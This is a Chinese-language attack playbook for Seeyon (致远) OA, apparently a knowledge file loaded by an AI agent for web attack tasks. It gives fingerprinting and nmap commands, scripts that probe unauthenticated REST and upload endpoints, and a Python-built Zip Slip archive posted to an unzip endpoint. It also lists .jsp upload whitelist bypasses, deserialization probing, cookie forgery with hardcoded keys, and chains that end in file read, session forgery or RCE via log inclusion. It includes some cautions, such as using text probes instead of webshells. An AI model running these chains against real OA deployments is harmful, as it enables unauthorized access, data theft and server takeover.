---
title: 致远 OA 未授权与组合利用
categories: ["web"]
topics: ["致远 OA", "未授权接口", "文件上传", "Session 伪造"]
signals: ["seeyon", "致远", "oa", "ajax.do", "wpsassist"]
load_when: 目标为致远 OA 系统、响应含 seeyon 特征，或需要分析 OA 类系统的未授权接口与上传链时
---

# 致远 OA 未授权与组合利用

> **适用版本**：致远 A8/A6/V5 系列（不同小版本接口命名与鉴权差异较大，均需实测）
> **最后更新**：2026-12-05
> **覆盖**：产品识别、未授权接口面、文件上传与压缩包解压、反序列化入口、Session 伪造思路、组合链设计
> **参考**：致远官方补丁公告、OA 安全研究社区、通用 Java Web 利用资料

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：访问根路径 302 到 `/seeyon/index.jsp` 或 `/seeyon/main.do`，页面 title 含"致远"或"协同"，静态资源路径带 `/seeyon/common/`。

5 分钟命令清单：

```bash
# 1. 指纹
curl -sI http://TARGET/ | grep -iE 'location|server|set-cookie'
curl -s http://TARGET/seeyon/index.jsp | grep -oE '<title>[^<]*' | head -1

# 2. 关键静态资源
curl -s -o /dev/null -w '%{http_code} /seeyon/common/\n' http://TARGET/seeyon/common/
curl -s -o /dev/null -w '%{http_code} /seeyon/management\n' http://TARGET/seeyon/management/

# 3. 未授权接口探测（注意：只做 GET 无参探测，不提交业务数据）
for p in /seeyon/rest/orgMember/ /seeyon/rest/attachment/ \
         /seeyon/ajax.do /seeyon/htmlofficeservlet \
         /seeyon/thirdpartyController.do /seeyon/wpsAssistServlet; do
  echo -n "$p -> "; curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "http://TARGET$p"
done

# 4. 版本线索
curl -s http://TARGET/seeyon/main.do | grep -oiE 'v[0-9]\.[0-9]+(\.[0-9]+)?' | head -5

# 5. 端口面（OA 常带 8080/8000/89 等多实例）
nmap -Pn -p 80,8080,8081,8000,89,443 TARGET
```

| 现象 | 推断 |
| --- | --- |
| `/seeyon/index.jsp` 200 | 标准致远入口，后续路径都以 `/seeyon/` 为前缀 |
| `/seeyon/rest/*` 返回 JSON 而非 302 登录页 | REST 接口未鉴权，可枚举数据 |
| `/seeyon/htmlofficeservlet` 返回 200 | 公文组件存在，历史上是上传/下载入口 |
| `/seeyon/management/` 可访问 | 管理端页面，可能含配置/日志 |
| 根路径 200 但无 seeyon 字样 | 可能是反代或其它 OA（泛微/蓝凌/华天），需换指纹 |
| 登录页有验证码但接口无验证码 | 可绕过前端直接打接口做爆破 |
| 响应头 `Set-Cookie: JSESSIONID=...` 无 `HttpOnly` | 便于 XSS 取 session |

## 核心知识点

### 未授权接口面

致远的前端路由多为 `*.do` / `*.jsp` + `method` 参数，鉴权由 `com.seeyon.ctp.common.web.filter.*` 统一拦截，但白名单里的接口（登录相关、附件预览、第三方集成回调、公文组件）往往不做权限校验。

典型未授权面分类：

| 类别 | 路径特征 | 风险 |
| --- | --- | --- |
| 登录/认证 | `/seeyon/main.do?method=login`、`/seeyon/login.do` | 弱口令、验证码绕过 |
| REST 接口 | `/seeyon/rest/**` | 数据枚举、越权读写 |
| 附件预览/下载 | `/seeyon/rest/attachment/file/*`、`/seeyon/fileUpload.do` | 任意文件读取 |
| 第三方回调 | `/seeyon/thirdpartyController.do` | 回调未校验来源 |
| 公文组件 | `/seeyon/htmlofficeservlet` | 上传/下载/命令历史面 |
| WPS 集成 | `/seeyon/wpsAssistServlet` | 文件操作 |
| 数据同步 | `/seeyon/agent/*`、`/seeyon/sync/*` | 内部同步接口外露 |
| 管理端 | `/seeyon/management/*` | 配置读取、日志下载 |

判断是否真未授权的方法：把响应与"已知需要登录的接口"（如 `/seeyon/main.do`）对比，未授权接口通常不返回 `302 → /seeyon/index.jsp?login`，而是直接返回 JSON/文件流。

### 文件上传与压缩包解压

OA 的上传点通常分两类：

1. **直传**：`multipart/form-data` 到 `fileUpload.do` 一类接口，服务端按扩展名白名单校验，但校验常在**保存后**或**仅校验 Content-Type**。
2. **压缩包解压**：上传 zip，服务端解压到 `upload/` 目录。这是 OA 里最经典的组合面——解压逻辑不校验内部文件名，可写入 `../` 路径或直接落地 `.jsp`。

解压链的关键观察点：

- 解压目标目录是否在 Web 可访问路径下（`/seeyon/upload/`、`/seeyon/file/`）。
- 解压时是否过滤 `../`（Zip Slip）。若不过滤，可写到 Web 根任意位置。
- 是否只校验外层 zip 后缀，内部文件名完全不看。
- 解压后是否重命名（有些实现会加随机前缀，此时需要能预测或能列目录）。

一个通用验证思路（不上传 webshell）：上传一个只含 `test.txt` 的 zip，确认解压后文件出现在可访问路径，再决定是否进一步利用。

### 反序列化入口

OA 系统的反序列化面通常出现在：

- **Session 持久化**：部分 OA 把 session 序列化到磁盘/缓存，读取时反序列化，若可控制文件则形成链。
- **RMI/HTTPInvoker 端点**：`/seeyon/remoting/*` 一类，Spring `HttpInvokerServiceExporter` 直接反序列化请求体。
- **缓存组件**：老版本可能引入 `commons-collections`，配合上面的上传面可打通。

判断方法：向疑似端点 POST 一个 `ac ed 00 05` 开头的字节流，看响应是否 `500` 且异常栈含 `ObjectInputStream`/`readObject`。注意这会产生服务端日志，属于有副作用探测。

### Session 伪造思路

思路分三层，从弱到强：

1. **Session 固定/预测**：观察 `JSESSIONID` 生成规律（是否时间戳+自增），若可预测则可劫持。
2. **Cookie 反序列化**：部分 OA 把用户信息序列化后 Base64 放进 Cookie（如 `loginSession`），服务端直接反序列化或按固定密钥解密。若能拿到密钥（源码泄露/配置泄露），可伪造任意用户。
3. **密钥泄露 + 签名伪造**：OA 常自带 `AES`/`DES` 工具类做 Cookie 加密，密钥硬编码在 jar 里。拿到 jar（通过任意文件读取或源码泄露）后即可离线伪造管理员 Cookie。

验证思路：登录一个低权限账号，抓 Cookie，尝试改动其中一段字节，若服务端报解密错误而非"未登录"，说明 Cookie 参与加密/序列化，值得深挖。这一步属于**授权后**测试，不要在未授权状态盲改。

### 常见路径与组合链

泛化的组合链设计（不针对具体版本编号）：

- **链 A：上传 → 解压 → 访问**：未授权上传 zip → Zip Slip 写到 web 目录 → 直接访问触发。
- **链 B：任意文件读取 → 源码/jar → 密钥 → Cookie 伪造**：读 `WEB-INF/classes/` 或 `seeyon/WEB-INF/lib/` 下的 jar，反编译找硬编码密钥。
- **链 C：未授权 REST → 附件 ID 枚举 → 下载他人附件**：`/seeyon/rest/attachment/file/{id}` 递增枚举。
- **链 D：管理端日志 → 日志包含**：`/seeyon/management/` 下载日志，若日志内容可控（UA、参数），配合 LFI 形成 RCE。
- **链 E：反序列化端点 → gadget**：需要目标 classpath 有对应依赖，成功率取决于版本。

## 攻击链与解题流程

### Step 1：指纹与版本收敛

**目的**：确认是致远、什么大版本、有哪些组件。
**命令**：
```bash
curl -s http://TARGET/seeyon/index.jsp -o /tmp/idx.html
grep -oE '(seeyon|致远|协同)[^<"]{0,20}' /tmp/idx.html | head
curl -s -o /dev/null -w '%{http_code}\n' http://TARGET/seeyon/common/js/jquery.js
```
**前提**：HTTP 可达。
**失败分支**：404 → 换 `/seeyon/main.do`、`/seeyon/login.jsp`；全 404 → 可能不是致远，或部署在非标准 context path，试 `/oa/`、`/`。

### Step 2：枚举未授权接口

**目的**：找到不需要登录就能返回数据的接口。
**命令**：
```bash
for p in /seeyon/rest/orgMember/ /seeyon/rest/attachment/ /seeyon/rest/affair/ \
         /seeyon/thirdpartyController.do /seeyon/htmlofficeservlet; do
  code=$(curl -s -o /tmp/r.txt -w '%{http_code}' "http://TARGET$p")
  echo "$p $code $(head -c 80 /tmp/r.txt | tr -d '\n')"
done
```
**前提**：目标未对 `/seeyon/rest/` 做 IP 白名单。
**失败分支**：全部 302 → 有统一鉴权，转 Step 3 找上传点或转管理端弱口令。

### Step 3：定位上传/解压点

**目的**：找到能把文件写到服务器上的入口。
**命令**：
```bash
# 找上传表单
curl -s http://TARGET/seeyon/main.do | grep -oiE 'action="[^"]*upload[^"]*"'
# 直接探测常见上传端点（不带文件，只看是否 405/200）
curl -s -o /dev/null -w '%{http_code}\n' -X POST http://TARGET/seeyon/fileUpload.do
```
**前提**：已确认存在附件/公文组件。
**失败分支**：上传接口要求登录 → 先解决认证（弱口令/接口越权/Cookie 伪造）。

### Step 4：验证写入与可达性

**目的**：确认上传的文件能通过 HTTP 访问，且内容可控。
**命令**：
```bash
# 上传一个纯文本测试文件，确认落地路径
curl -s -F "file=@/tmp/probe.txt" "http://TARGET/seeyon/fileUpload.do?method=upload"
# 按返回的路径访问
curl -s "http://TARGET/seeyon/upload/probe.txt"
```
**前提**：上传接口可用。
**失败分支**：返回路径不可访问 → 目录不在 web 根下，改走解压链或找静态资源映射。

### Step 5：组合成完整利用

**目的**：把上传/读取/伪造串起来拿到权限。
**命令**：
```bash
# 示例：zip 内构造穿越路径（本地打包，注意只是验证思路）
cd /tmp && mkdir -p p && echo 'probe' > p/a.txt
python3 - <<'PY'
import zipfile
z = zipfile.ZipFile('/tmp/p.zip','w')
z.writestr('../../upload/probe2.txt','probe2')
z.close()
PY
curl -s -F "file=@/tmp/p.zip" "http://TARGET/seeyon/fileUpload.do?method=unzip"
curl -s -o /dev/null -w '%{http_code}\n' "http://TARGET/seeyon/upload/probe2.txt"
```
**前提**：目标存在解压功能且未过滤 `../`。
**失败分支**：解压被拒 → 检查是否只允许特定后缀；访问 404 → 目录名不对，用目录爆破定位。

## 常见变体与绕过

- **后缀白名单绕过**：`.jsp` 被拦时试 `.jspx`、`.jspf`、`.js%70`、`.JSP`、`a.jsp;.jpg`、`a.jsp::$DATA`（Windows ADS）。
- **Content-Type 只校验头**：改成 `image/jpeg` 但内容仍是 jsp。
- **双扩展名**：`a.jpg.jsp`，取决于服务端取第一段还是最后一段。
- **压缩包内文件名编码**：GBK/UTF-8 混用可绕过基于文件名的黑名单。
- **解压路径穿越**：`../../`、`..\\..\\`、绝对路径 `/opt/`，看服务端用什么 API（`ZipEntry.getName()` 原样拼接时最危险）。
- **上传后重命名**：若重命名为 UUID，需要能列目录或用错误回显推断。
- **REST 接口的 method 参数注入**：`?method=xxx` 指向不同后端方法，可能有未列入白名单的方法。
- **管理端默认口令**：`/seeyon/management/` 下常有默认账号，先试再爆破（注意锁定策略）。
- **日志包含**：把 payload 写进 UA/Referer，再通过管理端下载日志 + LFI 触发。

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 版本/备注 |
| --- | --- | --- |
| `curl` | 接口探测与上传 | 7.x 以上，支持 `-F` |
| `ffuf` / `dirsearch` | 路径爆破 | 字典需含 seeyon 专用路径 |
| `Burp Suite` | 手工改包、multipart 调试 | 任意版本 |
| `jd-cli` / `CFR` | 反编译 jar 找硬编码密钥 | 需 JDK 8+ |
| `python3 zipfile` | 构造穿越型 zip | 标准库即可 |
| `nuclei` | 批量指纹与已知模板 | 模板库需保持更新 |

### 未授权接口批量探测脚本

```python
import sys, requests
requests.packages.urllib3.disable_warnings()

BASE = sys.argv[1].rstrip('/')
paths = [
    '/seeyon/rest/orgMember/', '/seeyon/rest/attachment/', '/seeyon/rest/affair/',
    '/seeyon/thirdpartyController.do', '/seeyon/htmlofficeservlet',
    '/seeyon/wpsAssistServlet', '/seeyon/management/', '/seeyon/agent/',
]
for p in paths:
    try:
        r = requests.get(BASE + p, timeout=8, allow_redirects=False, verify=False)
        body = r.text[:100].replace('\n', ' ')
        print(f'{r.status_code:>3} {len(r.content):>7} {p} :: {body}')
    except Exception as e:
        print(f'ERR {p} {e}')
```

判断标准：`200` 且 body 不是登录页 HTML、`Content-Type` 为 `application/json` 或 `application/octet-stream` 的，优先跟进。

### Cookie 结构观察

```bash
curl -s -D- -o /dev/null http://TARGET/seeyon/main.do | grep -i '^set-cookie' | tee /tmp/cookies.txt
# 观察是否有多段、是否 Base64、长度是否随用户变化
for c in $(grep -oE '[A-Za-z0-9_]+=[^;]+' /tmp/cookies.txt | cut -d= -f1 | sort -u); do
  echo "cookie: $c"
done
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 302 当未授权 | 接口返回 302 但跟随后是登录页 | 用 `-o /dev/null -w '%{http_code}'` 且禁用跟随，看原始状态码 |
| 上传成功但访问 404 | 文件落盘但不在 web 目录 | 用目录爆破确认实际映射，或看响应里的绝对路径 |
| 解压链误判 | zip 上传成功但没解压 | 响应体是否含解压结果/文件列表；换参数名试 |
| 版本号猜错 | 路径全 404 | 用静态资源版本号、`/seeyon/common/` 下的 js 文件名辅助判断 |
| 把 REST 空响应当未授权 | 返回 `[]` 或 `{}` | 空 JSON 也可能表示鉴权通过但无数据，需构造已知存在的数据对比 |
| Cookie 改了字符直接 500 | 说明服务端在解密/反序列化 | 是好信号，进一步定位密钥；但不要在生产盲试 |
| 忽略多实例 | 80 端口正常但业务在 8080 | 扫端口并逐个指纹 |
| 爆破触发锁定 | 账号被锁 | 先看是否有锁定提示，控制频率，优先试默认口令 |

## 进阶方向

- **jar 反编译找硬编码密钥**：重点看 `com.seeyon.ctp.util.*`、`*.security.*` 包下的加解密工具类。
- **REST 接口的参数级越权**：同一接口换 `memberId`/`orgId` 看数据边界。
- **公文组件协议**：`htmlofficeservlet` 的请求体格式（含文件头、命令字），历史上是重点研究面。
- **解压实现的健壮性**：对比不同小版本的解压代码，找未过滤 `../` 的分支。
- **Session 共享组件**：若 OA 与门户/统一认证集成，session 共享组件的反序列化面往往比 OA 本身更脆弱。
- **日志包含链**：研究日志落盘路径与 web 可达路径的重合点。

## 参考来源

1. 致远互联官网（产品与补丁公告）— https://www.seeyon.com/（访问于 2026-12-05）
2. 致远互联安全公告页 — https://www.seeyon.com/security/（访问于 2026-12-05）
3. CNVD 国家信息安全漏洞共享平台 — https://www.cnvd.org.cn/（访问于 2026-12-05）
4. 先知社区 OA 安全研究专栏 — https://xz.aliyun.com/（访问于 2026-12-05）
5. FreeBuf 网络安全资讯 — https://www.freebuf.com/（访问于 2026-12-05）
6. Java 反序列化利用链速查 — https://github.com/GrrrDog/Java-Deserialization-Cheat-Sheet（访问于 2026-12-05）
7. OWASP File Upload Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html（访问于 2026-12-05）
8. OWASP Testing Guide - Authorization Testing — https://owasp.org/www-project-web-security-testing-guide/（访问于 2026-12-05）
9. vulhub 漏洞环境集合 — https://github.com/vulhub/vulhub（访问于 2026-12-05）
